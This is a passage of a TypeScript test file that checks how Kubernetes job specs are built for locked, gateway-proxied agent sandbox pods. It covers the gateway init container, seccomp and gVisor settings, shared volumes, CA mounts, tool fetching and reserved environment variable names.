  };
  const lockedRun = (over: Partial<RunJobInput> = {}) =>
    buildRunJob(input({ image, broker, locked, runnerSize, setupScript: 'npm ci', runnerTools: [tool], ...over }));
  const specOf = (j: V1Job) => {
    const spec = j.spec?.template.spec;
    if (!spec) throw new Error('no pod spec');
    return spec;
  };
  const byName = (j: V1Job, name: string) => {
    const spec = specOf(j);
    const found = [...(spec.initContainers ?? []), ...spec.containers].find((c) => c.name === name);
    if (!found) throw new Error(`no container ${name}`);
    return found;
  };
  const initNames = (j: V1Job) => specOf(j).initContainers?.map((c) => c.name);
  const envOf = (j: V1Job, name: string) => byName(j, name).env ?? [];
  const sharedMount = (profile: 'setup' | 'agent') => ({
    name: `gateway-shared-${profile}`,
    mountPath: '/run/agentdesk-gateway',
    readOnly: true,
  });
  const caMount = (profile: 'setup' | 'agent') => ({
    name: `gateway-shared-${profile}`,
    mountPath: '/etc/ssl/certs/ca-certificates.crt',
    subPath: 'ca-bundle.crt',
    readOnly: true,
  });
  const gvisor = (...profiles: string[]) =>
    Object.fromEntries(
      profiles.flatMap((profile) => {
        const prefix = `dev.gvisor.spec.mount.gateway-shared-${profile}`;
        return [
          [`${prefix}.share`, 'pod'],
          [`${prefix}.type`, 'tmpfs'],
          [`${prefix}.options`, 'rw'],
        ];
      }),
    );
  const sharedVolumes = (j: V1Job) =>
    (specOf(j).volumes ?? []).map((v) => v.name).filter((n) => n.startsWith('gateway-shared'));
  const mountsOf = (j: V1Job, name: string) => (byName(j, name).volumeMounts ?? []).map((m) => m.name);

  it('builds the same Full pod as before', () => {
    const job = buildRunJob(input({ broker }));
    expect(job).toEqual(buildRunJob(input({ broker, locked: undefined })));
    expect(JSON.stringify(job)).not.toMatch(/gateway|room\.sh|agentdesk\/room\.json|network-policy/);
    expect(job.spec?.template.spec?.resources).toBeUndefined();
    expect(job.spec?.template.metadata?.annotations).toBeUndefined();
  });

  it('looks names up as written first in a locked pod, so the gateway is asked for the site itself', () => {
    expect(specOf(lockedRun()).dnsConfig).toEqual({ options: [{ name: 'ndots', value: '1' }] });
    expect(specOf(buildRunJob(input({ broker }))).dnsConfig).toBeUndefined();
  });

  it('locks a run pod', () => {
    const job = lockedRun();
    expect(initNames(job)).toEqual(['gateway', 'fetch-tools', 'setup']);
    expect(byName(job, 'gateway')).toMatchObject({
      image,
      restartPolicy: 'Always',
      securityContext: { runAsUser: 10002, seccompProfile: { type: 'RuntimeDefault' } },
    });
    for (const name of ['setup', 'agent'] as const) {
      const c = byName(job, name);
      expect(c.securityContext?.seccompProfile).toEqual({ type: 'Localhost', localhostProfile: 'agentdesk/room.json' });
      expect(c.command).toEqual(['/usr/local/bin/room.sh', '/usr/local/bin/entrypoint.sh']);
      expect(c.resources?.limits?.['memory']).toBeUndefined();
      expect(c.resources?.limits?.['cpu']).toBeUndefined();
      expect(JSON.stringify(c)).not.toMatch(
        /broker-proxy-url|gateway-state|agentdesk-gateway\/|network-policy|"HTTPS_PROXY"/,
      );
      expect(c.volumeMounts).toContainEqual(sharedMount(name));
    }
    expect(specOf(job).resources).toEqual({ limits: { cpu: '4', memory: '8Gi' } });
  });

  it('runs the gateway with the proxy key, the broker CA, the policy file and its own CA folder', () => {
    const job = lockedRun({ locked: { allowCidrs: '10.0.0.0/8', profiles: bothLocked } });
    const gateway = byName(job, 'gateway');
    expect(gateway.command).toEqual(['node', '/usr/local/lib/agentdesk/gateway.mjs']);
    expect(gateway.startupProbe).toEqual({
      exec: { command: ['node', '/usr/local/lib/agentdesk/gateway.mjs', '--probe'] },
      periodSeconds: 1,
      failureThreshold: 60,
    });
    expect(gateway.securityContext).toMatchObject({
      allowPrivilegeEscalation: false,
      runAsNonRoot: true,
      runAsGroup: 10001,
      capabilities: { drop: ['ALL'] },
    });
    expect(gateway.resources).toBeUndefined();
    expect(gateway.env).toEqual([
      { name: 'GATEWAY_POLICY_FILE', value: '/etc/agentdesk-gateway/policy.json' },
      { name: 'GATEWAY_SHARED_DIR', value: '/run/agentdesk-gateway' },
      { name: 'GATEWAY_STATE_DIR', value: '/run/gateway-state' },
      { name: 'GATEWAY_BROKER_URL', valueFrom: { secretKeyRef: { name: `run-${RUN}`, key: BROKER_PROXY_URL_KEY } } },
      { name: 'GATEWAY_BROKER_CA_FILE', value: '/etc/agentdesk-gateway/broker-ca.crt' },
      { name: 'GATEWAY_ALLOW_CIDRS', value: '10.0.0.0/8' },
    ]);
    expect(gateway.volumeMounts).toEqual([
      { name: 'gateway-shared-setup', mountPath: '/run/agentdesk-gateway/setup' },
      { name: 'gateway-shared-agent', mountPath: '/run/agentdesk-gateway/agent' },
      { name: 'gateway-state', mountPath: '/run/gateway-state' },
      { name: 'gateway-config', mountPath: '/etc/agentdesk-gateway', readOnly: true },
    ]);
    const volumes = specOf(job).volumes ?? [];
    expect(volumes).toContainEqual({ name: 'gateway-shared-setup', emptyDir: {} });
    expect(volumes).toContainEqual({ name: 'gateway-shared-agent', emptyDir: {} });
    expect(volumes).toContainEqual({ name: 'gateway-state', emptyDir: { medium: 'Memory', sizeLimit: '1Mi' } });
    expect(NETWORK_POLICY_KEY).toBe('network-policy');
    expect(volumes).toContainEqual({
      name: 'gateway-config',
      secret: {
        secretName: `run-${RUN}`,
        items: [
          { key: 'network-policy', path: 'policy.json' },
          { key: BROKER_CA_KEY, path: 'broker-ca.crt' },
        ],
        defaultMode: 0o440,
      },
    });
    expect(volumes.map((v) => v.name)).not.toContain('broker-ca');
  });

  it('gives setup and agent the room env, the placeholders and the joined CA file, and no broker route', () => {
    const job = lockedRun();
    for (const name of ['setup', 'agent'] as const) {
      const env = envOf(job, name);
      expect(env).toContainEqual({ name: 'AGENTDESK_LOCKED', value: '1' });
      expect(env).toContainEqual({ name: 'NODE_USE_ENV_PROXY', value: '1' });
      expect(env).toContainEqual({ name: 'BROKER_CA_PATH', value: BROKER_CA_PATH });
      expect(env).toContainEqual({ name: 'GH_TOKEN', value: 'agentdesk-placeholder-gh' });
      expect(env.map((e) => e.name).filter((n) => /proxy|BROKER_HOSTS|EGRESS/i.test(n))).toEqual([
        'NODE_USE_ENV_PROXY',
      ]);
      expect(byName(job, name).volumeMounts).toContainEqual(caMount(name));
    }
  });

  it('keeps the requests and the ephemeral storage limit on the locked containers', () => {
    const job = lockedRun();
    for (const name of ['fetch-tools', 'setup', 'agent']) {
      expect(byName(job, name).resources).toEqual({
        requests: { cpu: '500m', memory: '1Gi' },
        limits: { 'ephemeral-storage': '4Gi' },
      });
    }
  });

  it('downloads the tools in fetch-tools and hands the folder to setup and agent', () => {
    const job = lockedRun();
    const fetcher = byName(job, 'fetch-tools');
    expect(fetcher.image).toBe(image);
    expect(fetcher.command).toEqual([
      'node',
      '/usr/local/lib/agentdesk/install-tools.mjs',
      '--fetch',
      '/run/agentdesk-tools',
    ]);
    expect(fetcher.env).toEqual([{ name: 'AGENTDESK_RUNNER_TOOLS', value: JSON.stringify([tool]) }]);
    expect(fetcher.volumeMounts).toEqual([{ name: 'tools-cache', mountPath: '/run/agentdesk-tools' }]);
    expect(fetcher.securityContext).toMatchObject({ runAsUser: 10001, seccompProfile: { type: 'RuntimeDefault' } });
    expect(specOf(job).volumes).toContainEqual({ name: 'tools-cache', emptyDir: {} });
    for (const name of ['setup', 'agent']) {
      expect(envOf(job, name)).toContainEqual({ name: 'AGENTDESK_TOOLS_LOCAL_DIR', value: '/run/agentdesk-tools' });
      expect(byName(job, name).volumeMounts).toContainEqual({
        name: 'tools-cache',
        mountPath: '/run/agentdesk-tools',
        readOnly: true,
      });
    }
  });

  it('has no fetch-tools on a resume or without a declared tool', () => {
    const resumed = lockedRun({ resume: true });
    const toolless = lockedRun({ runnerTools: [] });
    expect(initNames(resumed)).toEqual(['gateway']);
    expect(initNames(toolless)).toEqual(['gateway', 'setup']);
    for (const job of [resumed, toolless]) {
      expect(JSON.stringify(job)).not.toMatch(/tools-cache|AGENTDESK_TOOLS_LOCAL_DIR/);
      expect(byName(job, 'agent').command?.[0]).toBe('/usr/local/bin/room.sh');
    }
  });

  it('locks a setup test pod the same way', () => {
    const job = buildSetupTestJob(setupInput({ broker, locked, runnerSize }));
    expect(initNames(job)).toEqual(['gateway', 'setup']);
    expect(specOf(job).resources).toEqual({ limits: { cpu: '4', memory: '8Gi' } });
    for (const name of ['setup', 'agent']) {
      expect(byName(job, name).command?.[0]).toBe('/usr/local/bin/room.sh');
      expect(byName(job, name).securityContext?.seccompProfile?.type).toBe('Localhost');
    }
    expect(envOf(job, 'gateway')).toContainEqual({
      name: 'GATEWAY_BROKER_URL',
      valueFrom: { secretKeyRef: { name: `setup-test-${TEST_ID}`, key: BROKER_PROXY_URL_KEY } },
    });
  });

  it('refuses a locked pod without the broker', () => {
    expect(() => lockedRun({ broker: undefined })).toThrow('a locked pod needs the broker');
  });

  it('keeps the room and proxy env names reserved against project env', () => {
    for (const name of ['AGENTDESK_LOCKED', 'HTTPS_PROXY', 'NO_PROXY', 'BROKER_CA_PATH']) {
      const projectEnv = { plain: [{ name, value: 'x' }], secretNames: [] };
      expect(() => lockedRun({ projectEnv })).toThrow(ProjectEnvClashError);
    }
  });

  const expectLocked = (job: V1Job, name: 'setup' | 'agent') => {
    const c = byName(job, name);
    const env = envOf(job, name).map((e) => e.name);
    expect(c.securityContext?.seccompProfile).toEqual({ type: 'Localhost', localhostProfile: 'agentdesk/room.json' });
    expect(c.command).toEqual(['/usr/local/bin/room.sh', '/usr/local/bin/entrypoint.sh']);
    expect(env).toContain('AGENTDESK_LOCKED');
    expect(env.filter((n) => /^(https?|no)_proxy$|BROKER_HOSTS|EGRESS/i.test(n))).toEqual([]);
    expect(mountsOf(job, name)).not.toContain('broker-ca');
  };

  const expectFull = (job: V1Job, name: 'setup' | 'agent') => {
    const c = byName(job, name);
    const env = envOf(job, name);
    expect(c.securityContext?.seccompProfile).toEqual({ type: 'RuntimeDefault' });
    expect(c.command).toBeUndefined();
    for (const proxy of ['HTTPS_PROXY', 'https_proxy']) {
      expect(env.find((e) => e.name === proxy)?.valueFrom?.secretKeyRef?.key).toBe(BROKER_PROXY_URL_KEY);
    }
    expect(env).toContainEqual({ name: 'AGENTDESK_BROKER_HOSTS', value: 'api.anthropic.com' });
    expect(env.map((e) => e.name).filter((n) => /AGENTDESK_LOCKED|BROKER_CA_PATH|TOOLS_LOCAL/.test(n))).toEqual([]);
    expect(c.volumeMounts).toContainEqual({
      name: 'broker-ca',
      mountPath: BROKER_CA_PATH,
      subPath: 'broker-ca.crt',
      readOnly: true,
    });
    expect(mountsOf(job, name).filter((m) => /gateway|tools/.test(m))).toEqual([]);
  };

  it("each container mounts only its own profile's volume", () => {
    const job = lockedRun();
    expect(GATEWAY_SHARED_DIR).toBe('/run/agentdesk-gateway');
    expect(gatewaySharedVolume('setup')).toBe('gateway-shared-setup');
    for (const [name, other] of [['setup', 'agent'] as const, ['agent', 'setup'] as const]) {
      expect(byName(job, name).volumeMounts).toContainEqual(sharedMount(name));
      expect(byName(job, name).volumeMounts).toContainEqual(caMount(name));
      expect(mountsOf(job, name)).not.toContain(`gateway-shared-${other}`);
    }
    for (const c of [...(specOf(job).initContainers ?? []), ...specOf(job).containers]) {
      if (c.name === 'gateway') continue;
      expect((c.volumeMounts ?? []).map((m) => m.name).filter((n) => /gateway-(config|state)/.test(n))).toEqual([]);
    }
  });

  it.each([
    { lockedOne: 'setup', full: 'agent', profiles: { setup: 'setup' } },
    { lockedOne: 'agent', full: 'setup', profiles: { agent: 'agent' } },
  ] as const)('a mixed pod: $lockedOne locked, $full Full', ({ lockedOne, full, profiles }) => {
    const job = lockedRun({ locked: { allowCidrs: '', profiles } });
    expect(initNames(job)?.[0]).toBe('gateway');
    expectLocked(job, lockedOne);
    expectFull(job, full);
    expect(byName(job, lockedOne).volumeMounts).toContainEqual(sharedMount(lockedOne));
    expect(sharedVolumes(job)).toEqual([`gateway-shared-${lockedOne}`]);
    expect(specOf(job).volumes?.map((v) => v.name)).toContain('broker-ca');
    expect(job.spec?.template.metadata?.annotations).toEqual(gvisor(lockedOne));
  });

  it('a mixed pod keeps its cpu and memory limit on the pod only', () => {
    for (const profiles of [{ setup: 'setup' }, { agent: 'agent' }] as const) {
      const job = lockedRun({ locked: { allowCidrs: '', profiles } });
      expect(specOf(job).resources).toEqual({ limits: { cpu: '4', memory: '8Gi' } });
      for (const name of ['setup', 'agent']) {
        expect(byName(job, name).resources?.limits).toEqual({ 'ephemeral-storage': '4Gi' });
      }
      expect(specOf(job).dnsConfig).toEqual({ options: [{ name: 'ndots', value: '1' }] });
      for (const name of ['AGENTDESK_LOCKED', 'HTTP_PROXY', 'AGENTDESK_BROKER_HOSTS', 'BROKER_CA_PATH']) {
        const projectEnv = { plain: [{ name, value: 'x' }], secretNames: [] };
        expect(() => lockedRun({ locked: { allowCidrs: '', profiles }, projectEnv })).toThrow(ProjectEnvClashError);
      }
    }
  });

  it('a setup test locks both containers with setup', () => {
    const job = buildSetupTestJob(
      setupInput({ broker, locked: { allowCidrs: '', profiles: { setup: 'setup', agent: 'setup' } }, runnerSize }),
    );
    expect(sharedVolumes(job)).toEqual(['gateway-shared-setup']);
    for (const name of ['setup', 'agent']) {
      expect(byName(job, name).volumeMounts).toContainEqual(sharedMount('setup'));
    }
    expect(mountsOf(job, 'gateway')).toEqual(['gateway-shared-setup', 'gateway-state', 'gateway-config']);
    expect(job.spec?.template.metadata?.annotations).toEqual(gvisor('setup'));
  });

  it('a resume has no setup container', () => {
    const job = lockedRun({ resume: true, setupScript: 'npm ci' });
    expect(initNames(job)).toEqual(['gateway']);
    expect(sharedVolumes(job)).toEqual(['gateway-shared-agent']);
    expect(mountsOf(job, 'gateway')).toEqual(['gateway-shared-agent', 'gateway-state', 'gateway-config']);
    const setupOnly = { allowCidrs: '', profiles: { setup: 'setup' } } as const;
    expect(lockedRun({ resume: true, locked: setupOnly })).toEqual(lockedRun({ resume: true, locked: undefined }));
  });

  it('no setup script: agent alone is locked, and tools are fetched before it', () => {
    const job = lockedRun({ setupScript: null });
    expect(initNames(job)).toEqual(['gateway', 'fetch-tools']);
    expect(sharedVolumes(job)).toEqual(['gateway-shared-agent']);
    expectLocked(job, 'agent');
    expect(envOf(job, 'agent')).toContainEqual({ name: 'AGENTDESK_TOOLS_LOCAL_DIR', value: '/run/agentdesk-tools' });
  });

  it('plugins in setup: a run without a script locks setup under Setup and fetches the tools for it', () => {
    const job = lockedRun({
      setupScript: null,
      pluginsInSetup: true,
      locked: { allowCidrs: '', profiles: { setup: 'setup' } },
    });
    expect(initNames(job)).toEqual(['gateway', 'fetch-tools', 'setup']);
    expectLocked(job, 'setup');
  });

  it('fetch-tools runs when the container that installs the tools is locked', () => {
    const setupLocked = lockedRun({ locked: { allowCidrs: '', profiles: { setup: 'setup' } } });
    expect(initNames(setupLocked)).toEqual(['gateway', 'fetch-tools', 'setup']);
    expect(mountsOf(setupLocked, 'setup')).toContain('tools-cache');
    const agentLocked = lockedRun({ locked: { allowCidrs: '', profiles: { agent: 'agent' } } });
    expect(initNames(agentLocked)).toEqual(['gateway', 'setup']);
    expect(JSON.stringify(agentLocked)).not.toMatch(/tools-cache|AGENTDESK_TOOLS_LOCAL_DIR/);
    const noScript = lockedRun({ setupScript: null, locked: { allowCidrs: '', profiles: { agent: 'agent' } } });
    expect(initNames(noScript)).toEqual(['gateway', 'fetch-tools']);
  });

  it('gVisor notes are written per volume', () => {
    expect(lockedRun().spec?.template.metadata?.annotations).toEqual(gvisor('setup', 'agent'));
  });

  it("all Full is today's pod", () => {
    const full = lockedRun({ locked: undefined });
    for (const profiles of [{}, { agent: undefined, setup: undefined }]) {
      expect(JSON.stringify(lockedRun({ locked: { allowCidrs: '', profiles } }))).toBe(JSON.stringify(full));
    }
    expect(JSON.stringify(full)).not.toMatch(/gateway|room\.sh|tools-cache/);
  });

  it('fitsSecret counts the bytes of the values', () => {
    expect(fitsSecret({ a: 'x'.repeat(1_048_575), b: 'y' })).toBe(true);
    expect(fitsSecret({ a: 'x'.repeat(1_048_576), b: 'y' })).toBe(false);
    expect(fitsSecret({ a: 'é'.repeat(524_288) })).toBe(true);
    expect(fitsSecret({ a: 'é'.repeat(524_288), b: 'y' })).toBe(false);
  });
});
